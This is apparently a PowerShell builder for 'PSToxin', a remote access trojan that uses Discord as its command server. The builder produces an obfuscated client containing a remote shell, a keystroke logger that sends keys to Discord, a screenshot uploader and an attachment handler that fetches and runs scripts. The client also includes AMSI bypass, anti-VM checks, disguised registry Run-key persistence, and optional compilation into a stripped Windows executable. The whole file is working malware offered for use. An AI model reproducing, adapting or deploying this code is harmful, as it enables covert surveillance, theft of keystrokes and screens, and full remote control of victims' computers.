gc obfuscate.ps1|out-string|iex
function Write-Sync($str, [switch]$read) {
	$i = 0
	$colors = 91, 93, 92, 96, 94, 95
	$newstr = ([char[]]$str | % {"$([char]27)[$($colors[$i % 6])m$_$([char]27)[0m";$i++}) -join ''
	[Console]::Write($newstr)
	if ($read) {
		Read-Host
	}
}
function Write-Async($text) {
	$ps = [PowerShell]::Create()
	$null = $ps.AddScript({
		param($text)
		function rainbow($str, $rot) {
			$i = 6 - $rot
			$colors = 91, 93, 92, 96, 94, 95
			$newstr = ([char[]]$str | % {"$([char]27)[$($colors[$i % 6])m$_$([char]27)[0m";$i++}) -join ''
			[Console]::WriteLine($newstr)
		}
		for ($i = 0;; $i++, ($i %= 6)) {
			[Console]::CursorVisible = $false
			rainbow $text $i
			sleep -m 50
			[Console]::Clear()
		}
	}).AddArgument($text)
	$null = $ps.BeginInvoke()
	return $ps
}
function Get-Choice($text) {
	Write-Sync "$text (Y/N)"
	do {
		$choice = [Console]::ReadKey($true).Key
		if ($choice -eq "N") {
			return $false
		}
	}
	while ($choice -ne "Y")
	return $true
}
$logo = [char[]](9556, 9552, 9559, 32, 9556, 9552, 9569, 32, 9566, 9552, 9574, 9552, 9569, 32, 9556, 9552, 9559, 32, 9566, 9559, 9556, 9552, 9569, 32, 9573, 32, 9556, 9559, 32, 9573, 10, 9568, 9552, 9565, 32, 9562, 9552, 9559, 32, 32, 32, 9553, 32, 32, 32, 9553, 32, 9553, 32, 32, 9562, 9580, 9559, 32, 32, 9553, 32, 9553, 9562, 9559, 9553, 10, 9576, 32, 32, 32, 9566, 9552, 9565, 32, 32, 32, 9576, 32, 32, 32, 9562, 9552, 9565, 32, 9566, 9552, 9565, 9562, 9569, 32, 9576, 32, 9576, 32, 9562, 9565) -join ''
if (Test-Path "$pwd\client.config") {
	$cfg = gc "$pwd\client.config"
	$token = $cfg[0]
	$svrid = $cfg[1]
	$compile = [bool]::Parse($cfg[2])
	$key = $cfg[3]
	$iv = $cfg[4]
}
else {
	Write-Sync "$logo`n`n`n`n`n"
	$token = Write-Sync "Discord Bot Token: " -r
	$svrid = Write-Sync "Discord Server ID: " -r
	$compile = Get-Choice "Compile payload into a Windows executable?"
	[Console]::WriteLine()
	$aes = [Security.Cryptography.AES]::Create()
	$key = $aes.Key -join ","
	$iv = $aes.IV -join ","
	if (Get-Choice "Generate config?") {
		sc "client.config" "$token`n$svrid`n$compile`n$key`n$iv"
	}
	Sleep 1
	[Console]::Clear()
}

# this is the extension used by the encryptor and attachment handler for special encrypted attachments, the default extension is ".encrypted"
$encrypted_extension = ".encrypted"
# this is an override for the comment generator
$global:nocom = $true

$temp = Write-Async "Obfuscating command line..."
$commandline = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes((obfuscate ($amsi + ';$w=[Net.WebClient]::new();$w.Headers.Add("Authorization", "Bot ' + $token + '");$cid = (($w.DownloadString("https://discord.com/api/v10/guilds/' + $svrid + '/channels") | ConvertFrom-Json) | ? {$_.name -eq ((gpv "HKLM:\SOFTWARE\Microsoft\Cryptography" "MachineGUID") + "_cl")}).id;while ($true) {$w.Headers["Content-Type"] = "application/json";$r=$w.DownloadString("https://discord.com/api/v10/channels/" + $cid + "/messages");$z=$r|ConvertFrom-Json;$cmd=$z | ? { -not $_.author.bot } | select -f 1;if ($cmd.content -eq $pcmd) {sleep 5} elseif ($cmd.attachments.count -gt 0) {} else {try {$out=iex $cmd.content|Out-String;if (-not $out) {$out="(no output)"}} catch {$out = $_.Exception.Message};if ($out.length -gt 2000) {$x2 = for ($i = 0; $i -lt $out.length; $i += 2000) {$out.Substring($i, [Math]::Min(2000, $out.length - $i))};foreach ($out2 in $x2) {$x=@{ content = $out2 } | ConvertTo-Json;$w.Headers["Content-Type"] = "application/json";$w.UploadString("https://discord.com/api/v10/channels/" + $cid + "/messages", "POST", $x);sleep 1}}else {$w.Headers["Content-Type"] = "application/json";$x=@{ content = $out } | ConvertTo-Json;$w.UploadString("https://discord.com/api/v10/channels/" + $cid + "/messages", "POST", $x)};$pcmd = $cmd.content}}'))))
$temp.Stop()
# credits: https://github.com/sasqwatch/FunnyKeylogger/
[Console]::Clear()
$temp = Write-Async "Obfuscating keylogger..."
$keylogger = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes((obfuscate ($amsi + ';$w=[Net.WebClient]::new();$w.Headers.Add("Authorization", "Bot ' + $token + '");$cid = (($w.DownloadString("https://discord.com/api/v10/guilds/' + $svrid + '/channels") | ConvertFrom-Json) | ? {$_.name -eq ((gpv "HKLM:\SOFTWARE\Microsoft\Cryptography" "MachineGUID") + "_kl")}).id;Add-Type ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("dXNpbmcgU3lzdGVtOwp1c2luZyBTeXN0ZW0uVGV4dDsKdXNpbmcgU3lzdGVtLlRocmVhZGluZzsKdXNpbmcgU3lzdGVtLkRpYWdub3N0aWNzOwp1c2luZyBTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2VydmljZXM7CnVzaW5nIFN5c3RlbS5XaW5kb3dzLkZvcm1zOwpwdWJsaWMgc3RhdGljIGNsYXNzIFByb2dyYW0KewoJcHVibGljIHN0YXRpYyBTdHJpbmdCdWlsZGVyIGJ1ZiA9IG5ldyBTdHJpbmdCdWlsZGVyKCk7Cglwcml2YXRlIHN0YXRpYyBIb29rUHJvYyBob29rUHJvYyA9IEhvb2tDYWxsYmFjazsKCXByaXZhdGUgc3RhdGljIEludFB0ciBob29rSWQ7CglzdGF0aWMgUHJvZ3JhbSgpIHsKCQlUaHJlYWQgaG9vayA9IG5ldyBUaHJlYWQoZGVsZWdhdGUoKQoJCXsKCQkJaG9va0lkID0gU2V0SG9vayhob29rUHJvYyk7CgkJCUFwcGxpY2F0aW9uLlJ1bigpOwoJCQlVbmhvb2tXaW5kb3dzSG9va0V4KGhvb2tJZCk7CgkJfSk7CgkJaG9vay5Jc0JhY2tncm91bmQgPSB0cnVlOwoJCWhvb2suU2V0QXBhcnRtZW50U3RhdGUoQXBhcnRtZW50U3RhdGUuU1RBKTsKCQlob29rLlN0YXJ0KCk7Cgl9Cglwcml2YXRlIHN0YXRpYyBJbnRQdHIgU2V0SG9vayhIb29rUHJvYyBob29rUHJvYykKCXsKCQlJbnRQdHIgbW9kdWxlSGFuZGxlID0gR2V0TW9kdWxlSGFuZGxlKFByb2Nlc3MuR2V0Q3VycmVudFByb2Nlc3MoKS5NYWluTW9kdWxlLk1vZHVsZU5hbWUpOwoJCXJldHVybiBTZXRXaW5kb3dzSG9va0V4KDEzLCBob29rUHJvYywgbW9kdWxlSGFuZGxlLCAwKTsKCX0KCXByaXZhdGUgZGVsZWdhdGUgSW50UHRyIEhvb2tQcm9jKGludCBuQ29kZSwgSW50UHRyIHdQYXJhbSwgSW50UHRyIGxQYXJhbSk7Cglwcml2YXRlIHN0YXRpYyBJbnRQdHIgSG9va0NhbGxiYWNrKGludCBuQ29kZSwgSW50UHRyIHdQYXJhbSwgSW50UHRyIGxQYXJhbSkKCXsKCQlpZiAobkNvZGUgPj0gMCAmJiB3UGFyYW0gPT0gKEludFB0cikyNTYpCgkJewoJCQlpbnQgdmtDb2RlID0gTWFyc2hhbC5SZWFkSW50MzIobFBhcmFtKTsKCQkJc3RyaW5nIGtleSA9ICgoS2V5cyl2a0NvZGUpLlRvU3RyaW5nKCk7CgkJCWlmIChrZXkuTGVuZ3RoID4gMSkKCQkJCWtleSA9IHN0cmluZy5Gb3JtYXQoIlt7MH1dIiwga2V5KTsKCQkJYnVmLkFwcGVuZChrZXkpOwoJCX0KCQlyZXR1cm4gQ2FsbE5leHRIb29rRXgoaG9va0lkLCBuQ29kZSwgd1BhcmFtLCBsUGFyYW0pOwoJfQoJW0RsbEltcG9ydCgidXNlcjMyLmRsbCIpXQoJcHJpdmF0ZSBzdGF0aWMgZXh0ZXJuIGJvb2wgVW5ob29rV2luZG93c0hvb2tFeChJbnRQdHIgaGhrKTsKCVtEbGxJbXBvcnQoImtlcm5lbDMyLmRsbCIpXQoJcHJpdmF0ZSBzdGF0aWMgZXh0ZXJuIEludFB0ciBHZXRNb2R1bGVIYW5kbGUoc3RyaW5nIGxwTW9kdWxlTmFtZSk7CglbRGxsSW1wb3J0KCJ1c2VyMzIuZGxsIildCglwcml2YXRlIHN0YXRpYyBleHRlcm4gSW50UHRyIENhbGxOZXh0SG9va0V4KEludFB0ciBoaGssIGludCBuQ29kZSwgSW50UHRyIHdQYXJhbSwgSW50UHRyIGxQYXJhbSk7CglbRGxsSW1wb3J0KCJ1c2VyMzIuZGxsIildCglwcml2YXRlIHN0YXRpYyBleHRlcm4gSW50UHRyIFNldFdpbmRvd3NIb29rRXgoaW50IGlkSG9vaywgSG9va1Byb2MgbHBmbiwgSW50UHRyIGhNb2QsIHVpbnQgZHdUaHJlYWRJZCk7Cn0="))) -r System.Windows.Forms;while ($true) {if ([Program]::buf.Length -ge 1990) {$w.Headers["Content-Type"] = "application/json";$x=@{ content = [Program]::buf.ToString() } | ConvertTo-Json;$w.UploadString("https://discord.com/api/v10/channels/" + $cid + "/messages", "POST", $x);[Program]::buf.Clear()}}'))))
$temp.Stop()
[Console]::Clear()
$temp = Write-Async "Obfuscating screen logger..."
$screencapture = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes((obfuscate ($amsi + ';$w=[Net.WebClient]::new();$w.Headers.Add("Authorization", "Bot ' + $token + '");$cid = (($w.DownloadString("https://discord.com/api/v10/guilds/' + $svrid + '/channels") | ConvertFrom-Json) | ? {$_.name -eq ((gpv "HKLM:\SOFTWARE\Microsoft\Cryptography" "MachineGUID") + "_sc")}).id;Add-Type -A System.Drawing,System.Net.Http;while ($true) {$g=New-Guid;$f=$env:temp + "/" + $g + ".png";$res = (gwmi "Win32_VideoController").VideoModeDescription-split" x ";$width = $res[0].ToInt32($' + $rand + ');$height = $res[1].ToInt32($' + $rand + ');$bitmap = [Drawing.Bitmap]::new($width,$height);$graphics = [Drawing.Graphics]::FromImage($bitmap);$graphics.CopyFromScreen(0,0,0,0,([Drawing.Size]::new($width, $height)));$bitmap.Save($f);$client = [Net.Http.HttpClient]::new();$client.DefaultRequestHeaders.Authorization = [Net.Http.Headers.AuthenticationHeaderValue]::new("Bot", "' + $token + '");$content = [Net.Http.MultipartFormDataContent]::new();$fileContent = [Net.Http.ByteArrayContent]::new([IO.File]::ReadAllBytes($f));$content.Add($fileContent, "files[0]", "screen.png");$null = $client.PostAsync("https://discord.com/api/v10/channels/" + $cid + "/messages", $content).Result;ri $f;sleep 5}'))))
$temp.Stop()
[Console]::Clear()
$temp = Write-Async "Obfuscating attachment handler..."
$attachmenthandler = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes((obfuscate ($amsi + ';$w=[Net.WebClient]::new();$w.Headers.Add("Authorization", "Bot ' + $token + '");$cid = (($w.DownloadString("https://discord.com/api/v10/guilds/' + $svrid + '/channels") | ConvertFrom-Json) | ? {$_.name -eq ((gpv "HKLM:\SOFTWARE\Microsoft\Cryptography" "MachineGUID") + "_cl")}).id;$w.Headers.Add("Content-Type", "application/json");while ($true) {$z=$w.DownloadString("https://discord.com/api/v10/channels/" + $cid + "/messages") | ConvertFrom-Json;$cmd=($z | ? { -not $_.author.bot } | select -f 1).attachments;if ($cmd.count -gt 0) {$id = $cmd.id;if ($id -ne $prev) {$name=$cmd.filename;$content=(iwr $cmd.url -useb).Content;if ($name.endswith("' + $encrypted_extension + '")) {$name=$name-replace"' + $encrypted_extension + '$";$content=' + $decryptor_name + ' $content (' + $key + ') (' + $iv + ') $true};if ($name.endswith(".ps1")){if ($content.GetType().Name -ne "String") {$content=[Text.Encoding]::UTF8.GetString($content)};$content|iex} else {[IO.File]::WriteAllBytes($name,$content)};$prev = $id}};sleep 5}'))))
$temp.Stop()
# function {0} will randomly iterate through keys and will grab bits and pieces of other registry values in the key it chooses, combining them to make its own registry value, which it will then set to the content it was provided
# function {1} will generate a startup entry, making its name an amalgamation of other startup program names, and will then set its value to the content it was provided
# however, if the user does not have enough programs in startup, it will use the programs in the start menu instead
[Console]::Clear()
$temp = Write-Async "Obfuscating client installer..."
$script = obfuscate ($anti_vm + $lang_verify + $amsi.replace(";","`n") + ((@'

"PSToxin - https://github.com/Red-Shine/PSToxin-C2/"
iex ("function {0}"+([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("KCRkYXRhKSB7CglkbyB7CgkJW3N0cmluZ10ka2V5ID0gIkhLQ1U6XFNvZnR3YXJlIgoJCXdoaWxlICgkdHJ1ZSkgewoJCQlbc3RyaW5nW11dJGtleW9wdGlvbnM9KGdjaSAoJGtleSAtcmVwbGFjZSAiSEtFWV9DVVJSRU5UX1VTRVIiLCJIS0NVOiIpKS5uYW1lfD97JF8gLW5vdGluICgiSEtDVTpcU29mdHdhcmVcUG9saWNpZXMiLCAiSEtDVTpcU29mdHdhcmVcTWljcm9zb2Z0XFdpbmRvd3NcQ3VycmVudFZlcnNpb25cUG9saWNpZXMiKX0KCQkJaWYgKCRrZXlvcHRpb25zLmNvdW50IC1lcSAwIC1vciAhKEdldC1SYW5kb20gMTApKSB7YnJlYWt9CgkJCSRrZXk9R2V0LVJhbmRvbSAoJGtleW9wdGlvbnMpCgkJfQoJCSRrZXkgPSAka2V5IC1yZXBsYWNlICJIS0VZX0NVUlJFTlRfVVNFUiIsIkhLQ1U6IgoJCSRwcm9wZXJ0aWVzPShnaSAka2V5KS5wcm9wZXJ0eXw/eyRfLW5vdG1hdGNoIl5IS0VZXyJ9Cgl9Cgl3aGlsZSAoJHByb3BlcnRpZXMuY291bnQtbHQzKQoJJHZhbGlkID0gIiAiLCAiXyIsICItInw/eyRwcm9wZXJ0aWVzIC1tYXRjaCAkX30KCWlmICgkcHJvcGVydGllcyAtbWF0Y2ggIig/PVtBLVpdW2Etel0pIiAtb3IgISR2YWxpZCkgeyR2YWxpZCA9ICR2YWxpZCwgIiJ9CglkbyB7CgkJJHJlZ3ZhbD0oR2V0LVJhbmRvbSAoJHByb3BlcnRpZXN8JXskXyAtY3NwbGl0ICJbIF8tXXwoPz1bQS1aXVthLXpdKSJ9fD97JF8ubGVuZ3RoLWd0MX0pIC1jIChHZXQtUmFuZG9tICgyLi41KSkpIC1qb2luIChHZXQtUmFuZG9tIEAoJHZhbGlkKSkKCX0KCXdoaWxlICgkcmVndmFsIC1pbiAkcHJvcGVydGllcykKCSRudWxsID0gTmV3LUl0ZW1Qcm9wZXJ0eSAka2V5ICRyZWd2YWwgLXByICJzdHJpbmciIC12ICRkYXRhCglyZXR1cm4gInBvd2Vyc2hlbGwgLWVwIGJ5cGFzcyAtYyAoaWV4IChncHYgJyRrZXknICckcmVndmFsJykpIgp9"))))
iex ("function {1}"+([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("KCRkYXRhKSB7JGtleXM9KGdjaW0gJ1dpbjMyX1N0YXJ0dXBDb21tYW5kJykuTmFtZTtpZiAoJGtleXMuY291bnQgLWx0IDMpIHska2V5cyA9IChHZXQtU3RhcnRBcHBzKS5OYW1lIHwgJSB7JF8tcmVwbGFjZSdcLmxuayQnfX07JHJ1biA9IChnaSAiSEtDVTpcU29mdHdhcmVcTWljcm9zb2Z0XFdpbmRvd3NcQ3VycmVudFZlcnNpb25cUnVuIikuUHJvcGVydHk7ZG8geyRrZXk9KEdldC1SYW5kb20gKCRrZXlzfCV7JF8tc3BsaXQnICg/PSg/OlteKCldfFwoW14oKV0qXCkpKiQpJ318P3skXy5sZW5ndGgtZ3QxfSkgLWMgKEdldC1SYW5kb20gKDIuLjUpKSkgLWpvaW4gJyAnfSB3aGlsZSAoJGtleSAtaW4gJHJ1bik7JG51bGwgPSBOZXctSXRlbVByb3BlcnR5ICJIS0NVOlxTb2Z0d2FyZVxNaWNyb3NvZnRcV2luZG93c1xDdXJyZW50VmVyc2lvblxSdW4iICRrZXkgLXByIHN0cmluZyAtdiAkZGF0YX0="))))
$mguid = gpv "HKLM:\SOFTWARE\Microsoft\Cryptography" "MachineGUID"
$w=[Net.WebClient]::new()
$w.Headers.Add("Authorization", "Bot {6}")
$known = ($w.DownloadString("https://discord.com/api/v10/guilds/{7}/channels") | ConvertFrom-Json).name
foreach ($id in ("_cl", "_kl", "_sc")) {{
	if ($known -contains ($mguid + $id)) {{
		continue
	}}
	$body = @{{}}
	$body.Add("name", $mguid + $id)
	$body.Add("type", 0)
	$body = $body | ConvertTo-Json
	$w.Headers["Content-Type"] = "application/json"
	$null = $w.UploadString("https://discord.com/api/v10/guilds/{7}/channels", "POST", $body)
}}
$cldata={0} ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("{2}")))
$kldata={0} ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("{3}")))
$scdata={0} ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("{4}")))
$ahdata={0} ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("{5}")))
{1} ("cmd /c start conhost --headless "+$cldata+";cmd /c start conhost --headless "+$kldata+";cmd /c start conhost --headless "+$scdata+";cmd /c start conhost --headless "+$ahdata)
&"saps" "conhost" ("--headless "+$cldata)
&"saps" "conhost" ("--headless "+$kldata)
&"saps" "conhost" ("--headless "+$scdata)
&"saps" "conhost" ("--headless "+$ahdata)
'@) -f $resolver_name, $autorun_name,$commandline,$keylogger,$screencapture,$attachmenthandler,$token,$svrid))
<#
	when you (or they) run a client, it creates three new channels:
	command line: (MACHINE_GUID)_cl
	keylogger: (MACHINE_GUID)_kl
	screen capture: (MACHINE_GUID)_sc
	note that MACHINE_GUID is a special guid tied to your (or thier) computer
#>
if (!(Test-Path "$pwd\out")) {
	$null = md "$pwd\out"
}
sc "$pwd\out\client.ps1" $script -en utf8
$temp.Stop()
[Console]::Clear()
Write-Sync "Payload written successfully!"
Sleep 1
[Console]::Clear()
function no-reloc($path) {
	[byte[]]$bytes = [IO.File]::ReadAllBytes($path)
	$lfa = [BitConverter]::ToUInt32($bytes, 60)
	[Array]::Copy([BitConverter]::GetBytes([UInt16]([BitConverter]::ToUInt16($bytes, $lfa + 6) - 1)), 0, $bytes, $lfa + 6, 2)
	[Array]::Copy([BitConverter]::GetBytes([UInt16]([BitConverter]::ToUInt16($bytes, $lfa + 22) -bor 1)), 0, $bytes, $lfa + 22, 2)
	[Array]::Copy([byte[]]::new(8), 0, $bytes, $lfa + 160, 8)
	$i = $lfa + 24 + [BitConverter]::ToUInt16($bytes, $lfa + 20)
	while ([Text.Encoding]::ASCII.GetString($bytes, $i, 8) -ne ".reloc") {$i += 40}
	$end = [BitConverter]::ToUInt32($bytes, $i + 20) - 1
	[IO.File]::WriteAllBytes($path, $bytes[0..$end])
}
if (!$cfg) {
	$temp = Write-Async "Compiling encryptor..."
	$cs = @"
using System.IO;
using System.Security.Cryptography;
class Program
{
	static void Main(string[] args)
	{
		byte[] bytes = File.ReadAllBytes(args[0]);
		Aes aes = Aes.Create();
		aes.Key = new byte[32]{$key};
		aes.IV = new byte[16]{$iv};
		byte[] encryptedBytes = aes.CreateEncryptor().TransformFinalBlock(bytes, 0, bytes.Length);
		File.WriteAllBytes(args[0] + "$encrypted_extension", encryptedBytes);
	}
}
"@
	sc "$pwd\out\encryptor.cs" $cs
	[IO.File]::WriteAllBytes("$pwd\out\encryptor.res", @(0,0,0,0,8,0,0,0))
	&"$pwd/compiler/csc" /out:"$pwd\out\encryptor.exe" /t:winexe /win32res:"$pwd\out\encryptor.res" "$pwd\out\encryptor.cs" /nologo
	ri "$pwd\out\encryptor.cs"
	ri "$pwd\out\encryptor.res"
	no-reloc "$pwd\out\encryptor.exe"
	$temp.Stop()
	[Console]::Clear()
}

function my-ps2exe($src, $out = ($src -replace '\.[^.]+$')) {
	cpi $src $out
	$name = $out -replace '^.*\\'
	$stub = @"
using System;
using System.IO;
using System.Text;
using System.Reflection;
using System.Management.Automation;
class Program {
	static void Main() {
		Stream rsrc = Assembly.GetExecutingAssembly().GetManifestResourceStream("$name");
		string src = new StreamReader(rsrc, Encoding.UTF8).ReadToEnd();
		PowerShell ps = PowerShell.Create();
		ps.AddScript(src);
		ps.Invoke();
	}
}
"@
	sc "$out.cs" $stub
	<#
		dd 0 ; resource size (0)
		dd 8 ; header size (8)
		this resource is basically telling the compiler to add 0 bytes of resources so it doesn't add the stupid version info garbage and manifest
	#>
	[IO.File]::WriteAllBytes("$out.res", @(0,0,0,0,8,0,0,0))
	$asm = [Ref].Assembly.Location
	&"$pwd/compiler/csc" /out:"$out.exe" /res:$out /r:$asm /t:winexe /win32res:"$out.res" "$out.cs" /nologo /o /langversion:7.3
	ri $out
	ri "$out.cs"
	ri "$out.res"
	no-reloc "$out.exe"
}

if ($compile) {
	$temp = Write-Async "Compiling payload..."
	my-ps2exe "$pwd\out\client.ps1"
	ri "$pwd\out\client.ps1"
	$temp.Stop()
	[Console]::Clear()
}